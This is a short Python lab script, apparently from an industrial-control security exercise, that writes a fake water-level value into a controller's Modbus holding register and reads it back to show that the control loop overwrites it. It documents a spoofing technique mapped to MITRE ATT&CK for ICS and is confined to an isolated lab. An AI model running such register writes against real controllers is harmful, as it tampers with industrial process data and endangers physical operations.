#!/usr/bin/env python3
"""
Attack 2 — False Sensor-Data Injection             [RESULT: FAILS BY DESIGN]

Try to falsify the reported level by writing the measured LEVEL_MM holding
register, then read it back. It never holds: LEVEL_MM is a controller-owned
OUTPUT that the control loop re-writes from the live sensor every 0.5 s, so
the fake value is overwritten within one control period.

This "failure" is itself a result — it shows the measured/reporting path is
spoof-resistant to a direct register write, and motivates Attack 4 (MITM),
where the data is altered IN TRANSIT instead. (See docs — Appendix B bounds
the persistence at one control period, 0.5 s.)

MITRE ATT&CK for ICS: T0856 Spoof Reporting Message / T0832 Manipulation of View.

RESPONSIBLE USE: isolated LogicLeak lab (192.168.50.0/24) only.
"""
import time
from _mb import client, rw

REG_LEVEL_MM = 0
FAKE_MM      = 20


def main():
    c = client()
    if not c.connect():
        print("[!] could not connect to the controller")
        return
    print(f"[*] writing fake LEVEL_MM = {FAKE_MM} mm, then reading it back 10x")
    for i in range(10):
        rw(c.write_register, REG_LEVEL_MM, FAKE_MM)
        r = rw(c.read_holding_registers, REG_LEVEL_MM, 1)
        val = r.registers[0] if not r.isError() else "err"
        note = "  <- fake held" if val == FAKE_MM else "  <- overwritten by control loop"
        print(f"    read {i}: {val} mm{note}")
        time.sleep(0.3)
    c.close()
    print("[*] expected: the true level, not 20 mm — the spoof does not persist")


if __name__ == "__main__":
    main()
